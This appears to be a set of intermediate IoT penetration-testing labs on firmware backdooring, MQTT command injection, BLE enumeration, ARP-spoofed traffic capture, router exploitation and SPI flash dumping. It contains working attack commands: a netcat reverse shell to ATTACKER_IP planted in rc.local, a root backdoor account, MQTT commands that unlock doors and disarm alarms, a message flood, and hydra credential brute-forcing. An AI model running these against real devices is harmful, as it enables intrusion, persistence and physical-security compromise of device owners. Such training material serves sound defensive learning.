# Intermediate Labs - IoT Pentesting

## Overview

These labs build on beginner skills to tackle realistic IoT exploitation scenarios. You'll work with real protocols, perform firmware modification, and exploit common IoT vulnerabilities.

**Difficulty:** Intermediate | **Time:** 2-4 hours per lab

**Prerequisites:** Completion of Beginner Labs

---

## Lab 7: Firmware Modification and Backdooring

### Objective
Extract a firmware image, modify the filesystem, and repack it -- demonstrating supply chain risk.

### Requirements
- Kali Linux with firmware-mod-kit
- Sample firmware (OpenWrt or DD-WRT image)
- binwalk, squashfs-tools

### Steps

```
Step 1: Extract the firmware
  binwalk -Me firmware.bin
  cd _firmware.bin.extracted/
  ls squashfs-root/

Step 2: Modify the filesystem
  # Add a backdoor user
  echo 'backdoor:$6$salt$hash:0:0:backdoor:/root:/bin/sh' >> squashfs-root/etc/passwd

  # Or add a reverse shell to startup
  cat >> squashfs-root/etc/rc.local << 'EOF'
  #!/bin/sh
  # Educational backdoor - DO NOT use maliciously
  /usr/bin/nc ATTACKER_IP 4444 -e /bin/sh &
  EOF
  chmod +x squashfs-root/etc/rc.local

  # Or plant an SSH key
  mkdir -p squashfs-root/root/.ssh
  cat your_pub_key.pub >> squashfs-root/root/.ssh/authorized_keys

Step 3: Repack the filesystem
  # Identify original SquashFS parameters
  unsquashfs -s original_squashfs.img
  # Note: block size, compression type

  # Repack with same parameters
  mksquashfs squashfs-root/ new_squashfs.img \
    -comp xz -b 262144 -noappend

Step 4: Rebuild the firmware (conceptual)
  # In practice, you'd need to:
  # 1. Replace the squashfs section in the original firmware
  # 2. Fix any checksums or headers
  # 3. firmware-mod-kit can help:
  ./build-firmware.sh

Step 5: Analyze the security implications
  # Document:
  # - Was the firmware signed? Could we modify freely?
  # - Does the device verify firmware integrity on boot?
  # - What could an attacker achieve with modified firmware?
  # - How would this be delivered? (evil maid, supply chain, MITM update)
```

### Checkpoint
- [ ] Extracted and modified firmware filesystem
- [ ] Added a persistence mechanism
- [ ] Repacked the firmware image
- [ ] Documented whether firmware signing would prevent this

---

## Lab 8: Exploiting MQTT Without Authentication

### Objective
Attack an unprotected MQTT broker to eavesdrop, inject commands, and demonstrate IoT control risks.

### Requirements
- MQTT broker (mosquitto, no auth configured)
- Python 3 with paho-mqtt
- Two terminals

### Steps

```
Step 1: Reconnaissance
  # Discover MQTT broker
  nmap -sV -p 1883,8883 192.168.1.0/24

  # Subscribe to ALL topics
  mosquitto_sub -h BROKER_IP -t '#' -v | tee mqtt_capture.txt
  # Let it run for several minutes to capture traffic

  # Subscribe to system info
  mosquitto_sub -h BROKER_IP -t '$SYS/#' -v

Step 2: Analyze captured traffic
  # Examine topics for patterns:
  cat mqtt_capture.txt | cut -d' ' -f1 | sort -u
  # Look for:
  # - Device names and locations
  # - Sensor data (temperature, motion, door status)
  # - Command topics (setpoint, lock, alarm)
  # - Credentials or tokens in payloads

Step 3: Command injection attack
  # If you found command topics, try injecting:
  # Smart thermostat
  mosquitto_pub -h BROKER_IP -t 'home/thermostat/setpoint' -m '99'

  # Smart lock
  mosquitto_pub -h BROKER_IP -t 'home/door/front/command' -m 'UNLOCK'

  # Smart alarm
  mosquitto_pub -h BROKER_IP -t 'home/alarm/command' -m 'DISARM'

Step 4: Data exfiltration via retained messages
  # Set retained message (persists even after disconnect)
  mosquitto_pub -h BROKER_IP -t 'exfil/test' -m 'attacker_data' -r

  # Verify it persists
  mosquitto_sub -h BROKER_IP -t 'exfil/#' -C 1

Step 5: Denial of service
  # Flood with messages (use responsibly in lab only)
  python3 -c "
import paho.mqtt.client as mqtt
import time
client = mqtt.Client()
client.connect('BROKER_IP', 1883)
for i in range(10000):
    client.publish(f'flood/topic/{i}', 'x' * 1000)
print('Done')
"

Step 6: Write detection rules
  # Create a Snort/Suricata rule to detect:
  # - Wildcard subscriptions (#)
  # - High message rates
  # - Messages to command topics from unknown sources
```

### Checkpoint
- [ ] Discovered and connected to MQTT broker
- [ ] Captured and analyzed topic structure
- [ ] Successfully injected commands to control topics
- [ ] Demonstrated data persistence with retained messages
- [ ] Wrote at least one IDS detection rule

---

## Lab 9: BLE Device Enumeration and Attack

### Objective
Discover, enumerate, and interact with BLE IoT devices to find security weaknesses.

### Requirements
- BLE-capable adapter (built-in or USB dongle)
- BLE device target (smart bulb, fitness tracker, or BLE dev board)
- Python 3 with bleak library

### Steps

```
Step 1: Scan for BLE devices
  # Using bluetoothctl
  bluetoothctl
  > scan on
  # Note all discovered devices: name, MAC, RSSI
  # Let scan run for 30-60 seconds
  > scan off
  > exit

  # Using Python
  python3 << 'EOF'
import asyncio
from bleak import BleakScanner

async def scan():
    devices = await BleakScanner.discover(timeout=10)
    for d in sorted(devices, key=lambda x: x.rssi or -100, reverse=True):
        print(f"{d.address}  RSSI:{d.rssi:>4}  {d.name or 'Unknown'}")

asyncio.run(scan())
EOF

Step 2: Enumerate services and characteristics
  python3 << 'EOF'
import asyncio
from bleak import BleakClient

async def enumerate(address):
    async with BleakClient(address) as client:
        for service in client.services:
            print(f"\nService: {service.uuid} - {service.description}")
            for char in service.characteristics:
                props = ', '.join(char.properties)
                print(f"  Char: {char.uuid}")
                print(f"    Props: {props}")
                if 'read' in char.properties:
                    try:
                        val = await client.read_gatt_char(char.uuid)
                        print(f"    Value: {val.hex()} ({val})")
                    except:
                        print(f"    Value: (read error)")

asyncio.run(enumerate("TARGET_MAC_ADDRESS"))
EOF

Step 3: Identify interesting characteristics
  # Look for:
  # - Writable characteristics (potential commands)
  # - Readable characteristics with device info
  # - Notify characteristics (streaming data)
  # Standard UUIDs:
  #   0x2A00 = Device Name
  #   0x2A29 = Manufacturer
  #   0x2A26 = Firmware Revision
  #   0x2A19 = Battery Level

Step 4: Read and write test
  # Read device name
  gatttool -b TARGET_MAC --char-read -a 0x0003

  # Write to a writable characteristic
  # CAUTION: This may trigger device actions
  gatttool -b TARGET_MAC --char-write-req -a HANDLE -n VALUE_HEX

Step 5: Monitor notifications
  python3 << 'EOF'
import asyncio
from bleak import BleakClient

def callback(sender, data):
    print(f"Notification from {sender}: {data.hex()}")

async def monitor(address, char_uuid):
    async with BleakClient(address) as client:
        await client.start_notify(char_uuid, callback)
        print("Monitoring... (Ctrl+C to stop)")
        await asyncio.sleep(60)
        await client.stop_notify(char_uuid)

asyncio.run(monitor("TARGET_MAC", "NOTIFY_CHAR_UUID"))
EOF

Step 6: Document findings
  # For each device:
  # - All services and characteristics
  # - Readable data (device info, status)
  # - Writable characteristics (commands)
  # - Whether authentication is required
  # - Data transmitted via notifications
```

### Checkpoint
- [ ] Discovered BLE devices in range
- [ ] Enumerated services and characteristics
- [ ] Read device information via BLE
- [ ] Identified writable characteristics
- [ ] Documented BLE attack surface

---

## Lab 10: Network Traffic Analysis of IoT Device

### Objective
Capture and analyze the network traffic of an IoT device to identify security issues.

### Requirements
- IoT device connected to network (smart plug, camera, or bulb)
- Wireshark, tcpdump
- ARP spoofing capability (optional)

### Steps

```
Step 1: Set up traffic capture
  # Option A: Mirror port on managed switch
  # Option B: ARP spoof to intercept traffic
  sudo apt install dsniff
  echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward
  sudo arpspoof -i eth0 -t DEVICE_IP GATEWAY_IP &
  sudo arpspoof -i eth0 -t GATEWAY_IP DEVICE_IP &

  # Start capture
  sudo tcpdump -i eth0 -w iot_traffic.pcap host DEVICE_IP
  # Let it run for 10-15 minutes during normal device usage

Step 2: Analyze with Wireshark
  wireshark iot_traffic.pcap

  # Statistics > Protocol Hierarchy
  # - What protocols is the device using?
  # - HTTP or HTTPS? MQTT? CoAP? DNS?

  # Statistics > Conversations
  # - What IPs does the device communicate with?
  # - How much data is transferred?

Step 3: Check for unencrypted data
  # Filter for HTTP
  # Display filter: http
  # Look for:
  # - API calls with credentials
  # - Device telemetry in cleartext
  # - Firmware update URLs

  # Filter for DNS
  # Display filter: dns
  # What domains does the device query?
  # Any suspicious or unexpected domains?

Step 4: Analyze TLS connections
  # Display filter: tls.handshake
  # Check:
  # - TLS version (1.0/1.1 = outdated)
  # - Cipher suites offered
  # - Certificate validation
  # - SNI (Server Name Indication) reveals destinations

Step 5: Look for data leaks
  # Search for sensitive strings
  strings iot_traffic.pcap | grep -i "password\|token\|key\|ssid"

  # Check for MAC address or serial number transmission
  strings iot_traffic.pcap | grep -i "mac\|serial\|uuid\|device_id"

Step 6: Create traffic profile
  # Document:
  # - Normal communication pattern
  # - Cloud services contacted
  # - Data transmitted (encrypted or not)
  # - Update check mechanism
  # - Any anomalies or concerns
```

### Checkpoint
- [ ] Captured IoT device network traffic
- [ ] Identified all protocols in use
- [ ] Checked for unencrypted data transmission
- [ ] Analyzed TLS configuration
- [ ] Created device traffic profile

---

## Lab 11: Exploiting a Vulnerable Router

### Objective
Find and exploit vulnerabilities in a consumer router using multiple techniques.

### Requirements
- Old router (TP-Link, D-Link, or Netgear -- buy used)
- OR RouterSploit framework with virtual target
- Kali Linux

### Steps

```
Step 1: Reconnaissance
  nmap -sV -sC -p- --open ROUTER_IP
  # Document all open ports and services

  # Check web interface
  curl -s http://ROUTER_IP/ | head -50
  # Note firmware version, model number

Step 2: Check for known vulnerabilities
  searchsploit "router_model"
  searchsploit "router_vendor"

  # Check RouterSploit
  python3 -m routersploit
  rsf> use scanners/autopwn
  rsf> set target ROUTER_IP
  rsf> run

Step 3: Test default credentials
  # Web interface
  curl -u admin:admin http://ROUTER_IP/
  curl -u admin:password http://ROUTER_IP/
  curl -u admin: http://ROUTER_IP/

  # Telnet
  hydra -l admin -P /usr/share/seclists/Passwords/Default-Credentials/default-passwords.txt \
    telnet://ROUTER_IP

Step 4: Extract firmware
  # Download from vendor website
  # OR extract via UART/SPI (if physical access)
  # OR dump from device web interface (backup config)
  curl http://ROUTER_IP/backup.cfg -o router_config.bin

Step 5: Analyze and exploit
  # Based on findings, attempt:
  # - Command injection via web interface
  # - Authentication bypass
  # - Config file download with credentials
  # - Buffer overflow on services

  # Document the full attack chain

Step 6: Post-exploitation
  # If shell access gained:
  cat /etc/passwd
  cat /tmp/etc/passwd  # Some routers use tmpfs
  nvram show | grep -i pass  # NVRAM credentials
  iptables -L  # Firewall rules
  cat /proc/net/arp  # Connected devices
```

### Checkpoint
- [ ] Completed full port scan and service enumeration
- [ ] Checked for known CVEs and exploits
- [ ] Tested default and common credentials
- [ ] Attempted at least one exploitation technique
- [ ] Documented complete attack chain

---

## Lab 12: SPI Flash Dumping

### Objective
Read firmware directly from an IoT device's SPI flash chip using hardware tools.

### Requirements
- IoT device with SPI flash chip (most routers have one)
- CH341A programmer OR Bus Pirate
- SOP8 test clip
- flashrom software

### Steps

```
Step 1: Identify the flash chip
  # Open the device
  # Find the SPI flash chip (usually 8-pin SOIC package)
  # Read the markings:
  # - Winbond W25Q64 = 8MB SPI flash
  # - Macronix MX25L12835F = 16MB
  # - GigaDevice GD25Q128 = 16MB
  # Google the part number for datasheet

Step 2: Connect the programmer
  # Using SOP8 test clip:
  # Clip onto the flash chip (align pin 1)
  # Connect to CH341A or Bus Pirate

  # CH341A pinout to SOP8:
  # Pin 1 (CS)   -> CH341A CS
  # Pin 2 (MISO) -> CH341A MISO
  # Pin 3 (WP)   -> CH341A WP (or 3.3V)
  # Pin 4 (GND)  -> CH341A GND
  # Pin 5 (MOSI) -> CH341A MOSI
  # Pin 6 (CLK)  -> CH341A CLK
  # Pin 7 (HOLD) -> CH341A HOLD (or 3.3V)
  # Pin 8 (VCC)  -> CH341A VCC

Step 3: Read the flash
  # Detect the chip
  flashrom -p ch341a_spi
  # Should show detected chip model

  # Read firmware
  flashrom -p ch341a_spi -r firmware_dump.bin

  # Read twice and compare (verify integrity)
  flashrom -p ch341a_spi -r firmware_dump2.bin
  md5sum firmware_dump.bin firmware_dump2.bin
  # Hashes MUST match!

Step 4: Analyze the dump
  binwalk firmware_dump.bin
  binwalk -Me firmware_dump.bin
  # Proceed with standard firmware analysis

Step 5: Document the process
  # Photos of chip, connections, and setup
  # Chip model and specifications
  # Dump file hashes
  # Any issues encountered
```

### Checkpoint
- [ ] Identified SPI flash chip model
- [ ] Connected programmer to chip
- [ ] Successfully read firmware dump
- [ ] Verified dump integrity (two matching reads)
- [ ] Extracted and analyzed firmware contents

---

## Summary and Next Steps

After completing these intermediate labs, you can:
- Modify firmware images (supply chain attack simulation)
- Exploit MQTT misconfigurations
- Enumerate and interact with BLE devices
- Analyze IoT network traffic
- Exploit vulnerable routers
- Extract firmware via SPI flash

**Next:** Move to [Advanced Labs](advanced-labs.md) for complex multi-stage attacks.

---

*Next: [Advanced Labs](advanced-labs.md)*
